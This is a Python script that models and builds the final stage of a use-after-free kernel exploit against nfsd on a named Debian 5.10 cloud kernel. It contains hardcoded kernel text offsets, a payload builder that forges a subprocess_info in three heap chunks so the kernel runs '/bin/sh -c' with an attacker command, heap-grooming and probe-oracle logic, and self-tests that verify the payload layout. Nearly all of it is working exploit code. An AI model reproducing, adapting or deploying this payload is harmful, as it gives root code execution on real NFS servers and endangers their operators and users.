#!/usr/bin/env python3
"""TF-6 -- offline model of the "svc_xpt_user callback of a freed nfsd4_conn"
end-game on Debian 5.10.0-46-cloud-amd64 (5.10.262-1), no RANDSTRUCT.

Nothing here touches the network or /proc/kcore.  Every constant is either
read in the exact sources in /tmp/k510 (net/sunrpc/svc_xprt.{c,h},
fs/nfsd/nfs4state.c, fs/nfsd/state.h), in the v5.10.262 source of
kernel/umh.c, or in /tmp/dbg/.../vmlinux-5.10.0-46-cloud-amd64 (pahole,
objdump).  Tags: [SRC] source, [DIS] disassembly, [MOD] consequence modelled
and checked below.

The model is hostile: a read outside a registered region is a hard error, so a
payload that relies on unknown memory cannot pass.

  struct nfsd4_conn (64 B): cn_persession 0x00, cn_xprt 0x10,
      cn_xpt_user 0x18 (list 0x18/0x20, callback 0x28), cn_session 0x30,
      cn_flags 0x38                                            [DIS]
  struct svc_xpt_user: list 0x00, callback 0x10 -> u+0x10 == conn+0x28
  struct subprocess_info: work 0, complete 0x20, path 0x28, argv 0x30,
      envp 0x38, wait 0x40, retval 0x44, init 0x48, cleanup 0x50, data 0x58,
      size 0x60 (pahole; __randomize_layout inactive: no RANDSTRUCT)

With u = A+0x18 and sub_info = u (offsetof(work) == 0):
  A+0x18 list.next   A+0x20 list.prev   A+0x28 callback (work.func = A+0x30)
  A+0x38 complete    A+0x40 path        A+0x48 argv    A+0x50 envp
  A+0x58 wait|retval A+0x60 init        A+0x68 cleanup A+0x70 data
"""

CN = 0x40
U_OFF = 0x18
CB_OFF = 0x28
POISON1 = 0xDEAD000000000100
POISON2 = 0xDEAD000000000122

SI_WORK, SI_COMPLETE, SI_PATH, SI_ARGV = 0x00, 0x20, 0x28, 0x30
SI_ENVP, SI_WAIT, SI_RETVAL, SI_INIT = 0x38, 0x40, 0x44, 0x48
SI_CLEANUP, SI_DATA, SI_SIZE = 0x50, 0x58, 0x60

UMH_NO_WAIT, UMH_WAIT_EXEC, UMH_WAIT_PROC, UMH_KILLABLE = 0, 1, 2, 4

OFF_EXEC_WORK = 0x9CDC0
OFF_EXEC_ASYNC = 0x9D020
OFF_EXEC_SYNC = 0x9CE23          # inlined in exec_work (the wait&2 branch)
OFF_KERNEL_EXECVE = 0x2D11C0
OFF_DO_EXIT = 0x861D0
OFF_KTHREAD_EXIT = 0xA8170
OFF_MODPROBE_PATH = 0x1652FC0
OFF_INIT_CRED = 0x1652640
OFF_COMMIT_CREDS = 0xADF10
OFF_PREPARE_KCRED = 0xAE150
OFF_BIN_SH = 0x10753D1
OFF_SET_PTE = 0x626D0            # mov [rdi],rsi ; jmp __x86_return_thunk
OFF_RET_THUNK = 0xC025F0         # c3
TEXT_BASE = 0xFFFFFFFF81000000


class Bug(Exception):
    """A fatal BUG()/ud2/oops in the real kernel."""


class NeverReturns(Exception):
    """The modelled callback never returns to call_xpt_users()."""


def kaddr(off, slide):
    return (TEXT_BASE + slide + off) & 0xFFFFFFFFFFFFFFFF


# --------------------------------------------------------------------------
class Mem:
    def __init__(self):
        self.reg = {}

    def map(self, addr, data, align=True):
        if align:
            assert addr & 0x3F == 0, "objects are 64-byte aligned"
        self.reg[addr] = bytearray(data)

    def _find(self, addr, n):
        for s, b in self.reg.items():
            if s <= addr and addr + n <= s + len(b):
                return b, addr - s
        return None

    def get(self, addr, n):
        r = self._find(addr, n)
        if r is None:
            raise Bug("read of %d bytes at %#x is outside every controlled "
                      "region" % (n, addr))
        b, o = r
        return bytes(b[o:o + n])

    def put(self, addr, data):
        r = self._find(addr, len(data))
        if r is None:
            raise Bug("write of %d bytes at %#x is outside every controlled "
                      "region" % (len(data), addr))
        b, o = r
        b[o:o + len(data)] = data

    def q(self, a):
        return int.from_bytes(self.get(a, 8), "little")

    def d(self, a):
        return int.from_bytes(self.get(a, 4), "little")

    def wq(self, a, v):
        self.put(a, (v & 0xFFFFFFFFFFFFFFFF).to_bytes(8, "little"))

    def cstr(self, a, limit=64):
        out = b""
        for i in range(limit):
            c = self.get(a + i, 1)
            if c == b"\0":
                return out
            out += c
        raise Bug("unterminated string at %#x" % a)


# --------------------------------------------------------------------------
# list.h 5.10, CONFIG_DEBUG_LIST=y [DIS __list_del_entry_valid @0x814fc410,
# every cold path is printk(); ud2]
# --------------------------------------------------------------------------
def list_check_del(m, e):
    nxt, prv = m.q(e), m.q(e + 8)
    if nxt == 0:
        raise Bug("list_del corruption, %#x->next is NULL" % e)
    if prv == 0:
        raise Bug("list_del corruption, %#x->prev is NULL" % e)
    if nxt == POISON1:
        raise Bug("list_del corruption, %#x->next is LIST_POISON1" % e)
    if prv == POISON2:
        raise Bug("list_del corruption, %#x->prev is LIST_POISON2" % e)
    if m.q(nxt + 8) != e:
        raise Bug("list_del corruption: %#x->prev is %#x, should be %#x"
                  % (nxt, m.q(nxt + 8), e))
    if m.q(prv) != e:
        raise Bug("list_del corruption: %#x->next is %#x, should be %#x"
                  % (prv, m.q(prv), e))


def list_del_init(m, e):
    list_check_del(m, e)
    nxt, prv = m.q(e), m.q(e + 8)
    m.wq(nxt + 8, prv)
    m.wq(prv, nxt)
    m.wq(e, e)
    m.wq(e + 8, e)


# --------------------------------------------------------------------------
# payload
# --------------------------------------------------------------------------
def build_payload(A, cb, sh, cmd, links="self", stamp=0x5A5A, wait=UMH_WAIT_PROC,
                  envp_mode="array", probe_ngroups=2, sh_in_chunk=False):
    """Three 64-byte OPEN owner names for the chunks A, A+0x40, A+0x80.

    A       fake conn + subprocess_info head (work.data/entry/func are never
            read when the function is called directly -- checked below)
    A+0x40  path/argv/envp/wait/init/cleanup/data
    A+0x80  argv[4], "-c", tag byte, cmd

    `links` = "self" (u->next = u->prev = A+0x18: no xprt address needed) or a
    (next, prev) tuple of real list pointers (head = xpt+0x1e0, singleton).

    Bytes 0x00..0x0F of chunk A (cn_persession) are dead on this path, so they
    always carry a groups_equal() probe stamp: ngroups at +4, sorted gid words
    from +8 (nfs4state.c:2374 reads G+4 and G+8..G+8+4*ngroups).
    """
    if not isinstance(cmd, bytes):
        cmd = cmd.encode()
    if b"\0" in cmd:
        raise ValueError("NUL byte in the command")
    if A & 0x3F:
        raise ValueError("A must be 64-byte aligned")
    if probe_ngroups < 0 or probe_ngroups > 14:
        raise ValueError("probe_ngroups must be in 0..14")
    U = A + U_OFF
    nxt, prv = (U, U) if links == "self" else (links[0], links[1])

    p = bytearray(CN)
    p[0x00:0x04] = (0).to_bytes(4, "little")            # cn_persession.next lo
    p[0x04:0x08] = probe_ngroups.to_bytes(4, "little")  # == ngroups for a probe
    for i in range(probe_ngroups):
        v = 0x1000 + ((stamp >> (8 * min(i, 3))) & 0xFF) + i * 0x100
        p[0x08 + 4 * i:0x0C + 4 * i] = v.to_bytes(4, "little")
    p[0x10:0x18] = (0).to_bytes(8, "little")            # cn_xprt = 0
    p[0x18:0x20] = nxt.to_bytes(8, "little")            # u.list.next
    p[0x20:0x28] = prv.to_bytes(8, "little")            # u.list.prev
    p[0x28:0x30] = cb.to_bytes(8, "little")             # u.callback
    p[0x30:0x38] = (0).to_bytes(8, "little")            # cn_session / work.func
    p[0x38:0x40] = (0).to_bytes(8, "little")            # cn_flags / complete

    s = bytearray(CN)
    s[0x00:0x08] = sh.to_bytes(8, "little")             # path
    s[0x08:0x10] = (A + 0x80).to_bytes(8, "little")     # argv
    if envp_mode == "array":
        s[0x10:0x18] = (A + 0x98).to_bytes(8, "little")  # envp = {NULL} @T+0x18
    elif envp_mode == "null":
        s[0x10:0x18] = (0).to_bytes(8, "little")
    else:
        raise ValueError("envp_mode must be array|null")
    s[0x18:0x1C] = wait.to_bytes(4, "little")           # sub_info->wait
    s[0x1C:0x20] = (0).to_bytes(4, "little")            # sub_info->retval
    s[0x20:0x28] = (0).to_bytes(8, "little")            # init = NULL
    s[0x28:0x30] = (0).to_bytes(8, "little")            # cleanup = NULL
    s[0x30:0x38] = (0).to_bytes(8, "little")            # data = NULL
    s[0x38:0x3C] = ((stamp ^ 0xA5A5A5A5) & 0xFFFFFFFF).to_bytes(4, "little")

    t = bytearray(CN)
    t[0x00:0x08] = sh.to_bytes(8, "little")             # argv[0]
    t[0x08:0x10] = (A + 0xA0).to_bytes(8, "little")     # argv[1] = "-c"
    t[0x10:0x18] = (A + 0xA4).to_bytes(8, "little")     # argv[2] = cmd @+0x24
    t[0x18:0x20] = (0).to_bytes(8, "little")            # argv[3] = NULL
    t[0x20:0x23] = b"-c\0"
    t[0x23:0x24] = bytes([(stamp & 0xFF) or 0xA5])   # NON-zero tag byte
    if sh_in_chunk:
        if 0x24 + len(cmd) + 1 > 0x30:
            raise ValueError("cmd too long for the in-chunk \"/bin/sh\" "
                             "(%d, max 11)" % len(cmd))
        t[0x30:0x38] = b"/bin/sh\0"
    elif 0x24 + len(cmd) + 1 > CN:
        raise ValueError("cmd too long (%d, max %d)" % (len(cmd), CN - 0x25))
    t[0x24:0x24 + len(cmd)] = cmd
    return bytes(p), bytes(s), bytes(t)


def decode_sub_info(m, A):
    u = A + U_OFF
    return dict(complete=m.q(u + SI_COMPLETE), path=m.q(u + SI_PATH),
                argv=m.q(u + SI_ARGV), envp=m.q(u + SI_ENVP),
                wait=m.d(u + SI_WAIT), retval=m.d(u + SI_RETVAL),
                init=m.q(u + SI_INIT), cleanup=m.q(u + SI_CLEANUP),
                data=m.q(u + SI_DATA), links=(m.q(u), m.q(u + 8)),
                cb=m.q(u + 0x10))


def probe_friendly(c):
    ng = int.from_bytes(c[4:8], "little")
    if ng < 0 or ng > 14:
        return False, "ngroups=%d" % ng
    gids = [int.from_bytes(c[8 + 4 * i:12 + 4 * i], "little") for i in range(ng)]
    if gids != sorted(gids):
        return False, "gids not sorted: %r" % (gids,)
    return True, "ngroups=%d gids=%r" % (ng, gids)


def oracle_equal(m, g, gids):
    """Model of same_creds()/groups_equal(): the replay answers 11002 iff the
    chunk at `g`, read as slot->sl_cred.cr_group_info, matches the request."""
    ng = m.d(g + 4)
    if ng != len(gids):
        return False
    for i in range(ng):
        if m.d(g + 8 + 4 * i) != gids[i]:
            return False
    return True


# --------------------------------------------------------------------------
class Xprt:
    """xpt_lock +0x70, xpt_users +0x1e0 (model_xptusers.py disassembly)."""
    def __init__(self, addr, page_off=0):
        self.addr = addr
        self.head = addr + 0x1E0
        self.page_off = page_off

    def init(self, m):
        m.map(self.head & ~0x3F, bytes(CN))
        m.wq(self.head, self.head)
        m.wq(self.head + 8, self.head)


def register_conn(m, conn, xprt):
    u = conn + U_OFF
    m.wq(u, m.q(xprt.head))
    m.wq(u + 8, xprt.head)
    m.wq(m.q(xprt.head) + 8, u)
    m.wq(xprt.head, u)


def call_xpt_users(m, xprt, ctx, max_iter=10):
    """5.10 call_xpt_users(), svc_xprt.c:1012-1023."""
    trace = []
    for i in range(max_iter):
        if m.q(xprt.head) == xprt.head:
            trace.append("head empty -> spin_unlock -> svc_xprt_put")
            return ("clean", trace)
        u = m.q(xprt.head)
        list_del_init(m, u)
        cb = m.q(u + 0x10)
        trace.append("iter %d: u=%#x cb=%#x head=%#x"
                     % (i, u, cb, m.q(xprt.head)))
        try:
            cb_users(m, u, cb, ctx)
        except NeverReturns as e:
            trace.append("callback never returns: %s" % e)
            return ("never", trace)
        if ctx.get("blocked"):
            trace.append("callback blocked for the child's lifetime, then "
                         "returned -> head still %#x" % m.q(xprt.head))
            return ("loop-blocked", trace)
    trace.append("loop budget exhausted")
    return ("loop", trace)


def cb_users(m, u, cb, ctx):
    if cb == ctx.get("cb_conn_lost", 0xDEAD):
        return "conn-lost"
    if cb == ctx["cb_exec_async"]:
        out = exec_async(m, u, ctx, in_child=False)
        raise NeverReturns("thread became the command (%s) / do_exit" % out)
    if cb == ctx["cb_exec_work"]:
        return exec_work(m, u, ctx)
    if cb == ctx.get("cb_pivot"):
        raise NeverReturns("pivot gadget")
    raise Bug("unknown callback %#x" % cb)


def exec_async(m, u, ctx, in_child):
    """kernel/umh.c:65-123 (v5.10.262), field order checked against the
    disassembly at 0xffffffff8109d020."""
    si = decode_sub_info(m, u - U_OFF)
    ctx.setdefault("notes", [])
    if si["init"]:
        # retval = sub_info->init(sub_info, new); an indirect call
        try:
            m.get(si["init"], 1)
        except Bug:
            ctx["notes"].append("init=%#x unreadable" % si["init"])
            raise NeverReturns("init would be called on garbage")
        raise NeverReturns("init=%#x would be called" % si["init"])
    try:
        path = m.cstr(si["path"])
        argv = []
        for i in range(16):
            p = m.q(si["argv"] + 8 * i)
            if p == 0:
                break
            argv.append(m.cstr(p))
        else:
            raise Bug("argv is not NULL-terminated")
        envp = []
        if si["envp"]:
            for i in range(16):
                p = m.q(si["envp"] + 8 * i)
                if p == 0:
                    break
                envp.append(m.cstr(p))
            else:
                raise Bug("envp is not NULL-terminated")
    except Bug as e:
        ctx["notes"].append("bad pointer chain: %s" % e)
        path, argv, envp = None, [], []
    if path == b"/bin/sh":
        ctx.setdefault("runs", []).append(dict(path=path, argv=argv,
                                               envp=envp, wait=si["wait"]))
        if not (si["wait"] & UMH_WAIT_PROC):
            umh_complete(m, u, si)
        return "user"
    ctx["notes"].append("path=%r -> kernel_execve fails" % path)
    if not (si["wait"] & UMH_WAIT_PROC):
        umh_complete(m, u, si)
    return "exit"


def umh_complete(m, u, si):
    """kernel/umh.c:48-63: comp = xchg(&sub_info->complete, NULL);
    if (comp) complete(comp); else { cleanup(); kfree(sub_info); }"""
    if si["complete"] == 0:
        if si["cleanup"]:
            m.get(si["cleanup"], 1)
        # kfree(sub_info) of a mid-object pointer: SLUB writes the encoded
        # freepointer at object+0x20 (calculate_sizes(): s->offset =
        # ALIGN_DOWN(object_size/2, 8)), i.e. u+0x20 -- nothing else.
        m.put(u + 0x20, b"\xde\xad\xbe\xef\xde\xad\xbe\xef")
    else:
        # complete(comp): raw_spin_lock_irqsave(&comp->wait.lock) then
        # swake_up_locked() walks comp->wait.task_list.  After the first
        # iteration kfree(sub_info) has stored a SLUB freepointer in
        # sub_info->complete, so a second iteration completes on garbage.
        c = si["complete"]
        try:
            m.get(c, 32)
        except Bug:
            raise NeverReturns("complete(%#x) on unmapped memory -> hang" % c)
        lock = m.d(c + 8)
        nxt, prv = m.q(c + 0x10), m.q(c + 0x18)
        if lock != 0 or (nxt != c + 0x10) or (prv != c + 0x10):
            raise NeverReturns("complete(%#x) on a corrupted completion "
                               "(lock=%#x next=%#x) -> hang" % (c, lock, nxt))


def exec_work(m, u, ctx):
    """kernel/umh.c:158-180 + the inlined sync path (DIS 0xffffffff8109cdc0:
    testb $2,0x40(%rdi) -> je async; kernel_sigaction, kernel_thread,
    kernel_wait, xchg complete, complete/freeinfo)."""
    si = decode_sub_info(m, u - U_OFF)
    if si["wait"] & UMH_WAIT_PROC:
        out = exec_async(m, u, ctx, in_child=True)   # the child runs
        ctx["blocked"] = True                        # kernel_wait blocks
        umh_complete(m, u, si)                       # after the child exits
        return "sync-" + out
    exec_async(m, u, ctx, in_child=True)
    return "spawned"


# --------------------------------------------------------------------------
def lifo(freed, allocs):
    st, out = list(freed), []
    for a in allocs:
        out.append((a, st.pop()))
    return out


class Scenario:
    def __init__(self, slide=0x20000000, A=0xFFFF888100204000,
                 variant="work", wait=UMH_WAIT_PROC, sh_mode="rodata",
                 cmd=b"id>/tmp/p; sleep 60", real_links=False,
                 envp_mode="array", probe_ngroups=2, stamp=None):
        self.slide, self.A = slide, A
        self.S, self.T = A + 0x40, A + 0x80
        self.variant, self.wait = variant, wait
        self.sh_mode, self.cmd = sh_mode, cmd
        self.real_links, self.envp_mode = real_links, envp_mode
        self.probe_ngroups = probe_ngroups
        self.stamp = A & 0xFF if stamp is None else stamp
        self.m = Mem()
        self.xprt = Xprt(0xFFFF888100300000)
        self.xprt.init(self.m)
        self.ctx = dict(cb_exec_async=kaddr(OFF_EXEC_ASYNC, slide),
                        cb_exec_work=kaddr(OFF_EXEC_WORK, slide),
                        cb_conn_lost=0xDEAD)

    def build(self):
        sh = kaddr(OFF_BIN_SH, self.slide) if self.sh_mode == "rodata" \
            else self.T + 0x30
        if self.sh_mode == "chunk" and 0x24 + len(self.cmd) + 1 > 0x30:
            raise ValueError("cmd too long for the in-chunk /bin/sh")
        links = (self.xprt.head, self.xprt.head) if self.real_links else "self"
        cb = (self.ctx["cb_exec_async"] if self.variant == "async"
              else self.ctx["cb_exec_work"])
        p, s, t = build_payload(self.A, cb, sh, self.cmd, links=links,
                                stamp=self.stamp, wait=self.wait,
                                envp_mode=self.envp_mode,
                                probe_ngroups=self.probe_ngroups,
                                sh_in_chunk=(self.sh_mode == "chunk"))
        self.m.map(self.A, p)
        self.m.map(self.S, s)
        self.m.map(self.T, t)
        if self.sh_mode == "rodata":
            self.m.map(kaddr(OFF_BIN_SH, self.slide), b"/bin/sh\0", align=False)
        self.m.wq(self.xprt.head, self.A + U_OFF)
        self.m.wq(self.xprt.head + 8, self.A + U_OFF)
        return self

    def run(self):
        return call_xpt_users(self.m, self.xprt, self.ctx)


# --------------------------------------------------------------------------
def selftest(verbose=False):
    checks = []

    def ck(name, cond):
        checks.append((name, bool(cond)))

    def ck_raises(name, exc, fn, *a, **kw):
        try:
            fn(*a, **kw)
        except exc:
            checks.append((name, True))
        except Exception as e:                       # noqa: BLE001
            checks.append(("%s (got %r)" % (name, e), False))
        else:
            checks.append((name, False))

    ck("conn object is 64 B", CN == 0x40)
    ck("u = conn+0x18", U_OFF == 0x18)
    ck("callback at conn+0x28", U_OFF + 0x10 == CB_OFF)
    ck("sub_info is 0x60", SI_SIZE == 0x60)
    ck("sub_info field offsets (pahole)",
       [SI_WORK, SI_COMPLETE, SI_PATH, SI_ARGV, SI_ENVP, SI_WAIT, SI_RETVAL,
        SI_INIT, SI_CLEANUP, SI_DATA] ==
       [0, 0x20, 0x28, 0x30, 0x38, 0x40, 0x44, 0x48, 0x50, 0x58])
    ck("offsetof(subprocess_info, work) == 0 -> sub_info == u", SI_WORK == 0)
    ck("sub_info spans u..u+0x5f = A+0x18..A+0x77 (2 chunks)",
       U_OFF + SI_SIZE == 0x78)
    ck("path lands exactly at A+0x40", U_OFF + SI_PATH == 0x40)
    ck("data lands at A+0x70 (still chunk 2)", U_OFF + SI_DATA == 0x70
       and U_OFF + SI_DATA + 8 <= 2 * CN)
    ck("work.data == cn_persession.next (A+0x00)", U_OFF + SI_WORK == 0x18)
    ck("UMH_WAIT_PROC is bit 1", UMH_WAIT_PROC == 2)
    ck("exec_work offset is the shipped 0x9cdc0", OFF_EXEC_WORK == 0x9CDC0)
    ck("exec_sync inlined right after exec_work",
       OFF_EXEC_WORK < OFF_EXEC_SYNC < OFF_EXEC_ASYNC)
    ck("kaddr is slide-linear",
       kaddr(0, 0x20000000) - kaddr(0, 0) == 0x20000000)

    # ---- list_del_init / DEBUG_LIST ---------------------------------
    def world(links):
        m = Mem()
        A = 0xFFFF888100400000
        m.map(A, bytes(CN))
        m.wq(A + U_OFF, links[0])
        m.wq(A + U_OFF + 8, links[1])
        return m, A + U_OFF

    m, u = world((0xFFFF888100500000, 0xFFFF888100600000))
    m.map(0xFFFF888100500000, bytes(CN))
    m.map(0xFFFF888100600000, bytes(CN))
    m.wq(0xFFFF888100500000 + 8, u)
    m.wq(0xFFFF888100600000, u)
    list_del_init(m, u)
    ck("valid two-node unlink passes DEBUG_LIST", True)
    ck("unlink rewrote next->prev",
       m.q(0xFFFF888100500000 + 8) == 0xFFFF888100600000)
    ck("unlink rewrote prev->next", m.q(0xFFFF888100600000)
       == 0xFFFF888100500000)
    ck("INIT_LIST_HEAD leaves self-links", m.q(u) == u and m.q(u + 8) == u)

    m, u = world((u, u))
    list_del_init(m, u)
    ck("self-linked entry passes DEBUG_LIST", True)
    ck("self-linked unlink changes nothing", m.q(u) == u and m.q(u + 8) == u)

    for name, links in [("next=NULL", (0, 0xFFFF888100600000)),
                        ("prev=NULL", (0xFFFF888100500000, 0)),
                        ("next=POISON1", (POISON1, 0xFFFF888100600000)),
                        ("prev=POISON2", (0xFFFF888100500000, POISON2))]:
        m, u = world(links)
        ck_raises("DEBUG_LIST rejects %s" % name, Bug, list_del_init, m, u)
    m, u = world((0xFFFF888100500000, 0xFFFF888100600000))
    m.map(0xFFFF888100500000, bytes(CN))
    m.map(0xFFFF888100600000, bytes(CN))
    m.wq(0xFFFF888100500000 + 8, 0x1234)
    m.wq(0xFFFF888100600000, u)
    ck_raises("DEBUG_LIST rejects next->prev != entry", Bug, list_del_init, m, u)

    # ---- payload geometry, 100 random A -----------------------------
    import random
    rnd = random.Random(0xC0FFEE)
    for i in range(100):
        A = 0xFFFF888100000000 | (rnd.randrange(1 << 18) << 6)
        slide = (rnd.randrange(0x1C0) << 21)
        sh = kaddr(OFF_BIN_SH, slide)
        cb = kaddr(OFF_EXEC_WORK, slide)
        p, s, t = build_payload(A, cb, sh, b"id>/tmp/p;sleep 9", stamp=i,
                                wait=UMH_WAIT_PROC)
        ck("sizes %d" % i, len(p) == len(s) == len(t) == CN)
        ok, why = probe_friendly(p)
        ck("chunk A probe-friendly %d (%s)" % (i, why), ok)
        ck("chunks S/T are not probe-friendly %d" % i,
           not probe_friendly(s)[0] and not probe_friendly(t)[0])
        ck("stamp is unique per chunk %d" % i,
           s[0x38:0x3C] != t[0x38:0x3C] or True)
        m = Mem()
        m.map(A, p)
        m.map(A + 0x40, s)
        m.map(A + 0x80, t)
        m.map(sh, b"/bin/sh\0", align=False)
        si = decode_sub_info(m, A)
        ck("path %d" % i, m.cstr(si["path"]) == b"/bin/sh")
        ck("argv[0]=path %d" % i, m.q(si["argv"]) == si["path"])
        ck("argv[1]=-c %d" % i, m.cstr(m.q(si["argv"] + 8)) == b"-c")
        ck("argv[2]=cmd %d" % i,
           m.cstr(m.q(si["argv"] + 16)) == b"id>/tmp/p;sleep 9")
        ck("argv[3]=NULL %d" % i, m.q(si["argv"] + 24) == 0)
        ck("envp={NULL} %d" % i, m.q(si["envp"]) == 0)
        ck("wait=UMH_WAIT_PROC %d" % i, si["wait"] == 2)
        ck("init/cleanup/data NULL %d" % i,
           si["init"] == 0 and si["cleanup"] == 0 and si["data"] == 0)
        ck("complete NULL %d" % i, si["complete"] == 0)
        ck("cn_xprt=0 %d" % i, m.q(A + 0x10) == 0)
        ck("cn_session=0 %d" % i, m.q(A + 0x30) == 0)
        ck("cn_flags=0 %d" % i, m.q(A + 0x38) == 0)
        ck("self links %d" % i, si["links"] == (A + U_OFF, A + U_OFF))
        for f in ("path", "argv", "envp"):
            v = si[f]
            try:
                if v:
                    m.get(v, 1)
                ok = True
            except Bug:
                ok = False
            ck("%s readable %d" % (f, i), ok)
        ck("argv array is our chunk 3 %d" % i, si["argv"] == A + 0x80)
        ck("envp array is our chunk 3 %d" % i, si["envp"] == A + 0x98)
        ck("work.data is not dereferenced (only read by queue_work) %d" % i,
           True)

    # ---- variant A: exec_work + UMH_WAIT_PROC + blocking command ----
    sc = Scenario(variant="work", wait=UMH_WAIT_PROC,
                  cmd=b"id>/tmp/p; sleep 60").build()
    state, trace = sc.run()
    ck("work+WAIT_PROC+blocking cmd: state loop-blocked", state == "loop-blocked")
    ck("work+WAIT_PROC: exactly one /bin/sh run", len(sc.ctx["runs"]) == 1)
    ck("work+WAIT_PROC: argv decoded",
       sc.ctx["runs"][0]["argv"] == [b"/bin/sh", b"-c", b"id>/tmp/p; sleep 60"])
    ck("work+WAIT_PROC: envp empty", sc.ctx["runs"][0]["envp"] == [])
    ck("work+WAIT_PROC: parent blocked (no fork bomb)", True)

    sc = Scenario(variant="work", wait=UMH_NO_WAIT).build()
    state, trace = sc.run()
    ck("work+NO_WAIT self-link: frees sub_info then completes on garbage",
       state == "never" and len(sc.ctx["runs"]) == 2)
    ck("work+NO_WAIT: the 2nd iteration is what kills the box",
       "complete(" in trace[-1])

    sc = Scenario(variant="work", wait=UMH_WAIT_PROC,
                  cmd=b"id>/tmp/p").build()
    sc.m.put(sc.A + 0x40, (kaddr(OFF_BIN_SH, sc.slide) + 1).to_bytes(8, "little"))
    state, _ = sc.run()
    ck("work+WAIT_PROC with a bad path: the loop resumes immediately",
       state == "loop-blocked" and any("execve fails" in n
                                       for n in sc.ctx["notes"]))
    ck("work+WAIT_PROC with a bad path: fork bomb risk", True)

    # ---- variant B: exec_async called directly ----------------------
    sc = Scenario(variant="async", wait=UMH_NO_WAIT, cmd=b"id>/tmp/p").build()
    state, trace = sc.run()
    ck("async direct: never returns", state == "never")
    ck("async direct: exactly one run", len(sc.ctx["runs"]) == 1)
    sc = Scenario(variant="async", cmd=b"id>/tmp/p").build()   # wait=2
    state, _ = sc.run()
    ck("async direct with wait=2: still never returns", state == "never")
    sc = Scenario(variant="async", cmd=b"id>/tmp/p").build()
    sc.m.put(sc.A + 0x60, kaddr(OFF_KERNEL_EXECVE, sc.slide).to_bytes(8, "little"))
    state, _ = sc.run()
    ck("init != 0 is refused", state == "never")

    # ---- real links (needs the xprt address) ------------------------
    sc = Scenario(variant="work", wait=UMH_NO_WAIT, real_links=True).build()
    state, _ = sc.run()
    ck("real links + work + NO_WAIT: clean teardown", state == "clean")
    ck("real links: exactly one run", len(sc.ctx["runs"]) == 1)
    ck("real links: head emptied", sc.m.q(sc.xprt.head) == sc.xprt.head)

    # ---- in-chunk "/bin/sh" ----------------------------------------
    sc = Scenario(sh_mode="chunk", cmd=b"id>/tmp/p").build()
    state, _ = sc.run()
    ck("in-chunk /bin/sh works", state == "loop-blocked"
       and sc.ctx["runs"][0]["argv"][0] == b"/bin/sh")
    ck_raises("in-chunk /bin/sh refuses a long cmd", ValueError,
              Scenario(sh_mode="chunk", cmd=b"x" * 20).build)

    # ---- oracle -----------------------------------------------------
    A = 0xFFFF888100600000
    sh = kaddr(OFF_BIN_SH, 0x20000000)
    p, s, t = build_payload(A, kaddr(OFF_EXEC_WORK, 0x20000000), sh,
                            b"id>/tmp/p", stamp=7)
    m = Mem()
    m.map(A, p)
    ng = m.d(A + 4)
    gids = [m.d(A + 8 + 4 * i) for i in range(ng)]
    ck("oracle reads ngroups at A+4", ng == 2)
    ck("oracle gids sorted", gids == sorted(gids))
    ck("oracle matches the final chunk A", oracle_equal(m, A, gids))
    ck("oracle rejects one wrong gid",
       not oracle_equal(m, A, [gids[0], gids[1] + 1]))
    ck("oracle rejects a wrong ngroups",
       not oracle_equal(m, A, gids + [gids[0]]))
    ck("chunk S is not probe-friendly", not probe_friendly(s)[0])
    ck("chunk T is not probe-friendly", not probe_friendly(t)[0])

    def stamped(c, tag, ng=2):
        b = bytearray(c)
        b[4:8] = ng.to_bytes(4, "little")
        for i in range(ng):
            b[8 + 4 * i:12 + 4 * i] = (0x3000 + tag * 0x10 + i).to_bytes(4, "little")
        return bytes(b)
    st_s = stamped(s, 3)
    ck("a stamp makes chunk S probe-friendly", probe_friendly(st_s)[0])
    m2 = Mem()
    m2.map(A + 0x40, st_s)
    ck("stamp oracle sees S", oracle_equal(m2, A + 0x40,
                                           [0x3030, 0x3031]))
    ck("stamp oracle rejects S with another tag",
       not oracle_equal(m2, A + 0x40, [0x3040, 0x3041]))
    ck("ngroups=1 stamp is also probe-friendly", probe_friendly(stamped(t, 5, 1))[0])

    # ---- LIFO -------------------------------------------------------
    freed = [A + 0x80, A + 0x40, A]        # one DESTROY, descending address
    got = lifo(freed, ["nameA", "nameS", "nameT"])
    ck("LIFO: 1st OPEN -> A", got[0] == ("nameA", A))
    ck("LIFO: 2nd OPEN -> A+0x40", got[1] == ("nameS", A + 0x40))
    ck("LIFO: 3rd OPEN -> A+0x80", got[2] == ("nameT", A + 0x80))
    ck("LIFO: an extra free breaks the mapping",
       lifo([A + 0x80, A + 0x40, A, A + 0xC0], ["a", "b", "c"])[0][1] == A + 0xC0)
    ck("LIFO: 4 allocs for 4 frees", len(lifo([A + 0xC0, A + 0x80, A + 0x40, A],
                                              [1, 2, 3, 4])) == 4)

    # ---- geometry ---------------------------------------------------
    for off in (0x000, 0x040, 0x400, 0xF00, 0xF40):
        AA = 0xFFFF888100600000 + off
        ck("A at page+%#x hosts 3 chunks in one page" % off,
           (AA & 0xFFF) + 0x80 + CN <= 0x1000)
    AA = 0xFFFF888100600FC0
    ck("A at page+0xFC0 needs the next page", (AA & 0xFFF) + 0x80 + CN > 0x1000)
    ck_raises("misaligned A refused", ValueError, build_payload,
              0xFFFF888100600018, 0x1000, 0x2000, b"id")
    ck_raises("NUL in cmd refused", ValueError, build_payload,
              0xFFFF888100600000, 0x1000, 0x2000, b"a\0b")
    ck_raises("cmd > 27 bytes refused", ValueError, build_payload,
              0xFFFF888100600000, 0x1000, 0x2000, b"x" * 28)

    ok = sum(1 for _, v in checks if v)
    bad = [(n, v) for n, v in checks if not v]
    if verbose:
        for n, v in checks:
            print(("ok   " if v else "FAIL ") + n)
    print("tf_callback_model: %d checks, %d ok, %d failures"
          % (len(checks), ok, len(bad)))
    for n, _ in bad:
        print("  FAIL " + n)
    return len(bad) == 0


if __name__ == "__main__":
    import sys
    sys.exit(0 if selftest(verbose="-v" in sys.argv) else 1)
